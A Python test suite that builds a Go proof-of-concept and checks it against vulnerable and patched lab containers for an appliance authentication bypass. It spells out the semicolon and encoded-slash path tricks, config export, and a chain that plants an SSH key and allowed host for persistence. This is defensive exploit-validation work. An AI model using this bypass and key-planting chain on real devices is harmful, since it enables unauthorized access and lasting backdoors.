#!/usr/bin/env python3
"""End-to-end tests for CVE-2026-152654 on the vulnerable and patched lab.

Starts both containers with ``docker compose up -d --build --force-recreate``,
builds the Go PoC, then asserts:

  vuln    12.4.3-03670 -> check VULNERABLE, exploit EXPLOITED, config export,
          SSH key install through PUT /Console/SSH + PendingChanges/Apply
  patched 12.4.3-04052 -> check/exploit NOT_VULNERABLE, alternate path returns
          HTTP 401, canonical path with credentials still works

Run:
  python -m unittest tests.test_versions -v
"""
from __future__ import annotations

import base64
import http.client
import json
import os
import shutil
import ssl
import subprocess
import tempfile
import time
import unittest
from pathlib import Path
from urllib.parse import urlsplit

ROOT = Path(__file__).resolve().parent.parent
VULN_URL = os.environ.get("VULN_URL", "https://127.0.0.1:18200")
PATCHED_URL = os.environ.get("PATCHED_URL", "https://127.0.0.1:18201")
VULN_ADDR = VULN_URL.split("://", 1)[1]
PATCHED_ADDR = PATCHED_URL.split("://", 1)[1]
BASIC = "Basic " + base64.b64encode(rb"local\admin:LabPassw0rd!").decode()
TEST_KEY = "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIOMqqnkVzrm0SdG6UOoqKLsabgH5C9okWi0dh2l9GKJl nullconsole@lab"


def run(cmd: list[str], *, timeout: int = 300) -> subprocess.CompletedProcess[str]:
    return subprocess.run(
        cmd,
        cwd=str(ROOT),
        capture_output=True,
        text=True,
        encoding="utf-8",
        errors="replace",
        timeout=timeout,
    )


def https_request(
    base_url: str,
    method: str,
    path: str,
    *,
    headers: dict[str, str] | None = None,
    body: bytes | None = None,
    timeout: float = 10.0,
) -> tuple[int, dict[str, str], bytes]:
    parsed = urlsplit(base_url)
    host = parsed.hostname or "127.0.0.1"
    port = parsed.port
    if port is None:
        raise RuntimeError(f"URL must include an explicit port: {base_url}")
    ctx = ssl._create_unverified_context()
    conn = http.client.HTTPSConnection(host, port, timeout=timeout, context=ctx)
    try:
        conn.request(method, path, body=body, headers=headers or {})
        resp = conn.getresponse()
        data = resp.read()
        return resp.status, {k.lower(): v for k, v in resp.getheaders()}, data
    finally:
        conn.close()


def wait_http(base_url: str, timeout: float = 180.0) -> None:
    deadline = time.time() + timeout
    last_error: Exception | None = None
    while time.time() < deadline:
        try:
            status, _, _ = https_request(base_url, "GET", "/healthz", timeout=3.0)
            if status == 200:
                return
            last_error = RuntimeError(f"/healthz returned HTTP {status}")
        except (OSError, http.client.HTTPException) as exc:
            last_error = exc
        time.sleep(1)
    raise RuntimeError(f"{base_url} did not become ready within {timeout}s: {last_error}")


def parse_report(text: str) -> dict[str, str]:
    out: dict[str, str] = {}
    for line in text.splitlines():
        if ":" not in line or line.startswith(" "):
            continue
        k, v = line.split(":", 1)
        out[k.strip()] = v.strip()
    return out


class TestCVE2026152654Versions(unittest.TestCase):
    @classmethod
    def setUpClass(cls) -> None:
        if shutil.which("docker") is None:
            raise unittest.SkipTest("docker is not installed")
        if shutil.which("go") is None:
            raise unittest.SkipTest("go toolchain is not installed")

        started = run(["docker", "compose", "up", "-d", "--build", "--force-recreate"], timeout=600)
        if started.returncode != 0:
            raise RuntimeError(f"docker compose up failed:\n{started.stdout}\n{started.stderr}")

        wait_http(VULN_URL)
        wait_http(PATCHED_URL)

        cls.tmp = Path(tempfile.mkdtemp(prefix="nullconsole-test-"))
        cls.bin = cls.tmp / ("nullconsole.exe" if os.name == "nt" else "nullconsole")
        built = run(["go", "build", "-o", str(cls.bin), "."])
        if built.returncode != 0:
            raise RuntimeError(f"go build failed:\n{built.stdout}\n{built.stderr}")

    @classmethod
    def tearDownClass(cls) -> None:
        shutil.rmtree(getattr(cls, "tmp", ""), ignore_errors=True)
        # containers stay running for manual inspection, like the other labs

    def poc(self, *args: str) -> tuple[str, dict[str, str], str]:
        report = self.tmp / "result.txt"
        report.unlink(missing_ok=True)
        result = run([str(self.bin), *args, "-no-color", "-o", str(report)], timeout=90)
        text = report.read_text(encoding="utf-8", errors="replace") if report.exists() else result.stdout
        return text, parse_report(text), result.stdout + result.stderr

    # --- baseline and patched health ----------------------------------

    def test_00_direct_api_requires_auth(self) -> None:
        for base in (VULN_URL, PATCHED_URL):
            status, _, body = https_request(base, "GET", "/Console/SystemStatus")
            self.assertEqual(status, 401, (base, body))
            status, _, body = https_request(base, "GET", "/.;/Console/SystemStatus")
            if base == PATCHED_URL:
                self.assertEqual(status, 401, body)
            else:
                self.assertEqual(status, 200, body)

        status, _, body = https_request(
            PATCHED_URL, "GET", "/Console/SystemStatus", headers={"Authorization": BASIC}
        )
        self.assertEqual(status, 200, body)
        info = json.loads(body)
        self.assertEqual(info.get("firmware"), "12.4.3-04052")

    # --- vulnerable lab ------------------------------------------------

    def test_01_vuln_check(self) -> None:
        _, rep, raw = self.poc("check", "-t", VULN_URL)
        self.assertEqual(rep.get("status"), "VULNERABLE", raw)
        self.assertEqual(rep.get("baseline_http"), "401", raw)
        self.assertEqual(rep.get("firmware"), "12.4.3-03670", raw)
        self.assertEqual(rep.get("model"), "SMA 8200v", raw)
        self.assertIn(
            rep.get("variant"),
            {
                "semicolon-dot",
                "semicolon-traversal",
                "semicolon-console",
                "double-slash",
                "encoded-slash",
            },
            raw,
        )

    def test_02_vuln_exploit_read(self) -> None:
        _, rep, raw = self.poc("exploit", "-t", VULN_URL)
        self.assertEqual(rep.get("status"), "EXPLOITED", raw)
        self.assertEqual(rep.get("firmware"), "12.4.3-03670", raw)
        self.assertEqual(rep.get("ssh_read"), "true", raw)
        self.assertEqual(rep.get("ssh_enabled"), "false", raw)
        self.assertEqual(rep.get("ssh_authorized_keys"), "0", raw)
        self.assertEqual(rep.get("sessions_read"), "true", raw)
        self.assertEqual(rep.get("routes_read"), "true", raw)

    def test_03_vuln_config_export(self) -> None:
        export = self.tmp / "sma-config.aea"
        export.unlink(missing_ok=True)
        _, rep, raw = self.poc("exploit", "-t", VULN_URL, "-export", str(export))
        self.assertEqual(rep.get("status"), "EXPLOITED", raw)
        self.assertTrue(export.exists(), raw)
        data = export.read_bytes()
        self.assertTrue(data.startswith(b"SMA1000-AEA-LAB"), data[:32])
        self.assertEqual(int(rep.get("export_bytes", "0")), len(data), raw)
        self.assertIn(b'"mode":"vuln"', data)

    def test_04_vuln_ssh_key_chain(self) -> None:
        key_file = self.tmp / "id_ed25519.pub"
        key_file.write_text(TEST_KEY + "\n", encoding="utf-8")
        _, rep, raw = self.poc(
            "exploit",
            "-t",
            VULN_URL,
            "-ssh-key",
            str(key_file),
            "-allow-host",
            "203.0.113.10/32",
        )
        self.assertEqual(rep.get("status"), "EXPLOITED", raw)
        self.assertEqual(rep.get("ssh_config_written"), "true", raw)
        self.assertEqual(rep.get("pending_applied"), "true", raw)
        self.assertEqual(rep.get("ssh_after_enabled"), "true", raw)
        self.assertEqual(rep.get("ssh_after_keys"), "1", raw)
        self.assertEqual(rep.get("ssh_key_added"), "true", raw)
        self.assertIn("203.0.113.10/32", rep.get("ssh_allowed_hosts", ""), raw)

        # Independent check of the live lab state through the alternate path.
        status, _, body = https_request(VULN_URL, "GET", "/.;/Console/SSH")
        self.assertEqual(status, 200, body)
        policy = json.loads(body)
        self.assertTrue(policy.get("enabled"), policy)
        self.assertIn("203.0.113.10/32", policy.get("allowedHosts", []), policy)
        self.assertIn(TEST_KEY, policy.get("authorizedKeys", []), policy)

    # --- patched lab ---------------------------------------------------

    def test_05_patched_check(self) -> None:
        _, rep, raw = self.poc("check", "-t", PATCHED_URL)
        self.assertEqual(rep.get("status"), "NOT_VULNERABLE", raw)
        self.assertEqual(rep.get("baseline_http"), "401", raw)
        self.assertNotIn("variant", rep, raw)

    def test_06_patched_exploit(self) -> None:
        export = self.tmp / "patched.aea"
        export.unlink(missing_ok=True)
        _, rep, raw = self.poc("exploit", "-t", PATCHED_URL, "-export", str(export))
        self.assertEqual(rep.get("status"), "NOT_VULNERABLE", raw)
        self.assertFalse(export.exists(), raw)

    def test_07_patched_forced_variant(self) -> None:
        _, rep, raw = self.poc("check", "-t", PATCHED_URL, "-variant", "semicolon-dot")
        self.assertEqual(rep.get("status"), "NOT_VULNERABLE", raw)
        self.assertIn("variant semicolon-dot HTTP 401", rep.get("detail", ""), raw)


if __name__ == "__main__":
    unittest.main(verbosity=2)
